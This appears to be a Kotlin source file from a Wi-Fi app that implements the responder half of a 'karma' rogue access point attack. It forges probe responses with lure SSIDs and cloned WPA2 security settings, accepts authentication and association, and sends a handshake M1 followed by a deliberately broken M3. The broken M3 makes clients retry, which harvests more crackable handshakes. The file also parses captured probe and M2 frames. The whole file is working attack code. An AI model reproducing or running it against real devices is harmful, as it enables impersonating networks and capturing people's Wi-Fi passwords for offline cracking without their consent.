package com.whyfi.app.usbmon

/**
 * 🧲 The 802.11 responder half of karma (plan Task 1,
 * docs/superpowers/specs/2026-12-31-karma-attack-design.md): we are the
 * rogue AP — probe responses with the lure SSID + cloned RSN, open-auth
 * and association responses, and the AP side of the WPA2 4-way: an M1
 * with OUR ANonce, then a garbage-MIC M3 so the client drops off and
 * retries (each retry another crackable pair for the 🔑 lucky shot).
 *
 * Every frame takes a [seq] — the per-client 802.11 sequence counter
 * (the review: a responder repeating seq 0 risks the client's duplicate
 * detection dropping everything after the first frame). Bytes are full
 * 802.11 frames WITHOUT the FCS: `karmaSend` appends it natively when
 * recording into the capture. EAPOL-Key layout mirrors EapolKey.h /
 * LuckyShot (nonce 17, MIC 81) — keep the three in sync.
 */
object KarmaFrames {

    private fun header(fc0: Int, fc1: Int, addr1: ByteArray, addr2: ByteArray, addr3: ByteArray, seq: Int): ByteArray {
        require(addr1.size == 6 && addr2.size == 6 && addr3.size == 6)
        val h = ByteArray(24)
        h[0] = fc0.toByte()
        h[1] = fc1.toByte()
        addr1.copyInto(h, 4)
        addr2.copyInto(h, 10)
        addr3.copyInto(h, 16)
        // Sequence control: fragment 0, seq in bits 4..15, LE 16-bit field.
        h[22] = ((seq shl 4) and 0xff).toByte()
        h[23] = ((seq shr 4) and 0xff).toByte()
        return h
    }

    /** The WPA2-PSK/CCMP RSN IE (element 48): version 1, group CCMP, one
     *  pairwise CCMP, one AKM PSK, capabilities 0 — no PMF, so SAE
     *  clients stay away exactly as the lucky shot's crackability wants.
     *  Length 0x14 = 20 content bytes (security review caught 0x12). */
    fun rsnPskIe(): ByteArray = byteArrayOf(
        0x30, 0x14, 0x01, 0x00,
        0x00, 0x0f, 0xac.toByte(), 0x04,
        0x01, 0x00,
        0x00, 0x0f, 0xac.toByte(), 0x04,
        0x01, 0x00,
        0x00, 0x0f, 0xac.toByte(), 0x02,
        0x00, 0x00,
    )

    /** Probe response: the lure. Fixed params (TSF 0, interval 100,
     *  capability ESS+privacy), then SSID, supported rates and the RSN.
     *  SSIDs are max 32 bytes — a longer one means a malformed probe and
     *  would make our own response non-conformant, so it is refused. */
    fun probeResp(our: ByteArray, client: ByteArray, ssid: String, rsnIe: ByteArray, seq: Int): ByteArray {
        val ssidBytes = ssid.toByteArray()
        require(ssidBytes.size <= 32) { "SSID over 32 bytes: ${ssidBytes.size}" }
        val body = ByteArray(12)                                   // TSF + interval + cap
        body[8] = 100                                              // interval 100 LE
        body[10] = 0x11                                             // ESS + privacy
        return header(0x50, 0x00, client, our, our, seq) + body +
            byteArrayOf(0, ssidBytes.size.toByte()) + ssidBytes +
            byteArrayOf(1, 8, 0x82.toByte(), 0x84.toByte(), 0x8b.toByte(), 0x96.toByte(),
                0x0c, 0x12, 0x18, 0x24) +
            rsnIe
    }

    /** Open-system auth response: algorithm 0, sequence 2, status 0. */
    fun authResp(our: ByteArray, client: ByteArray, seq: Int): ByteArray =
        header(0xb0, 0x00, client, our, our, seq) +
            byteArrayOf(0, 0, 2, 0, 0, 0)

    /** Association response: ESS+privacy, status 0, AID, rates. */
    fun assocResp(our: ByteArray, client: ByteArray, aid: Int, seq: Int): ByteArray =
        header(0x10, 0x00, client, our, our, seq) +
            byteArrayOf(0x11, 0, 0, 0, (aid and 0xff).toByte(), (aid shr 8).toByte()) +
            byteArrayOf(1, 8, 0x82.toByte(), 0x84.toByte(), 0x8b.toByte(), 0x96.toByte(),
                0x0c, 0x12, 0x18, 0x24)

    /** The EAPOL-Key body common to M1/M3 (descriptor RSN, key len 16). */
    private fun eapolKey(keyInfo: Int, anonce: ByteArray, replayCounter: Long): ByteArray {
        val b = ByteArray(97)                                      // through the MIC (81..96)
        b[0] = 2                                                   // EAPOL version 2
        b[1] = 3                                                    // EAPOL-Key
        val len = 95                                                // body after the 4-byte EAPOL header
        b[2] = ((len shr 8) and 0xff).toByte()
        b[3] = (len and 0xff).toByte()
        b[4] = 2                                                    // descriptor: RSN
        b[5] = ((keyInfo shr 8) and 0xff).toByte()
        b[6] = (keyInfo and 0xff).toByte()
        b[7] = 0x00; b[8] = 0x10                                     // key length 16 (CCMP TK)
        for (i in 0 until 8) b[9 + i] = ((replayCounter shr ((7 - i) * 8)) and 0xff).toByte()
        anonce.copyInto(b, 17)
        // IV/RSC/KeyID stay zero; the MIC (81..96) is zero — M1 never has
        // one, M3's zeroed MIC is the garbage that fails the client.
        return b + byteArrayOf(0, 0)                                // key data length 0
    }

    private fun eapolFromAp(payload: ByteArray, our: ByteArray, client: ByteArray, seq: Int): ByteArray =
        header(0x08, 0x02, client, our, our, seq) +                // data, FromDS
            byteArrayOf(0xaa.toByte(), 0xaa.toByte(), 0x03, 0, 0, 0, 0x88.toByte(), 0x8e.toByte()) +
            payload

    /** M1: pairwise + ack (0x008a), our ANonce — the client's M2 answers
     *  with a MIC keyed by the real PSK (the SSID matches, so the PMK
     *  matches). That M2 is the catch. */
    fun m1(our: ByteArray, client: ByteArray, anonce: ByteArray, replayCounter: Long, seq: Int): ByteArray =
        eapolFromAp(eapolKey(0x008a, anonce, replayCounter), our, client, seq)

    /** M3: pairwise+ack+mic+secure+encKeyData (0x13ca) with a ZEROED MIC —
     *  the client's check fails, it drops off and retries, giving us
     *  another pair. The nonce repeats ours (the AP's own). */
    fun m3(our: ByteArray, client: ByteArray, anonce: ByteArray, replayCounter: Long, seq: Int): ByteArray =
        eapolFromAp(eapolKey(0x13ca, anonce, replayCounter), our, client, seq)

    // ---- The drain-side parsers (plan Task 5) ----------------------------
    // karmaEvents() hands back "kind<TAB>hex" lines; these turn the frames
    // into Karma.In events. Keep them tolerant: the native gate (KarmaDrain.h)
    // already filtered what arrives here, so anything unparseable is skipped,
    // never thrown.

    /** The transmitter's MAC (addr2), colon formatted. */
    fun transmitter(frame: ByteArray): String =
        (0 until 6).joinToString(":") { "%02x".format(frame[10 + it]) }

    private fun ieString(frame: ByteArray, from: Int, eid: Int): String? {
        var i = from
        while (i + 2 <= frame.size) {
            val id = frame[i].toInt() and 0xff
            val len = frame[i + 1].toInt() and 0xff
            if (i + 2 + len > frame.size) return null
            if (id == eid) {
                val raw = frame.copyOfRange(i + 2, i + 2 + len)
                // Fail closed on non-UTF-8 SSIDs (security review): a lossy
                // decode would answer the client with a DIFFERENT ssid and
                // salt the crack wrongly — no lure rather than a wrong one.
                val str = String(raw, Charsets.UTF_8)
                return if (str.toByteArray(Charsets.UTF_8).contentEquals(raw)) str else null
            }
            i += 2 + len
        }
        return null
    }

    /** A probe request's SSID IE (empty when broadcast). */
    fun probeSsid(frame: ByteArray): String = ieString(frame, 24, 0) ?: ""

    /** An association request's SSID IE — after capability + listen (4), or
     *  the reassoc form's + current-AP (10). */
    fun assocSsid(frame: ByteArray): String {
        val fixed = if ((frame[0].toInt() and 0xf0) == 0x20) 10 else 4
        return ieString(frame, 24 + fixed, 0) ?: ""
    }

    /** Is this EAPOL-Key frame the client's M2 (mic set, ack clear)? The
     *  header offset mirrors the native gate's computation (security review:
     *  gate-vs-consumer differential — a QoS data frame's LLC sits 2 bytes
     *  later than a plain one's). */
    fun isEapolM2(frame: ByteArray): Boolean {
        if (frame.size < 24 + 9 || (frame[0].toInt() and 0x0c) != 0x08) return false
        if ((frame[1].toInt() and 0x03) == 0x03) return false  // WDS
        val qos = (frame[0].toInt() and 0x80) != 0
        val hdr = 24 + (if (qos) 2 else 0) + (if (qos && (frame[1].toInt() and 0x80) != 0) 4 else 0)
        if (frame.size < hdr + 8 + 9) return false
        if (frame[hdr] != 0xaa.toByte() || frame[hdr + 1] != 0xaa.toByte() || frame[hdr + 2] != 0x03.toByte() ||
            frame[hdr + 6] != 0x88.toByte() || frame[hdr + 7] != 0x8e.toByte()) return false
        val e = frame.copyOfRange(hdr + 8, frame.size)
        if (e.size < 7 || e[1].toInt() != 3) return false
        val ki = ((e[5].toInt() and 0xff) shl 8) or (e[6].toInt() and 0xff)
        return ki and 0x0100 != 0 && ki and 0x0080 == 0
    }
}
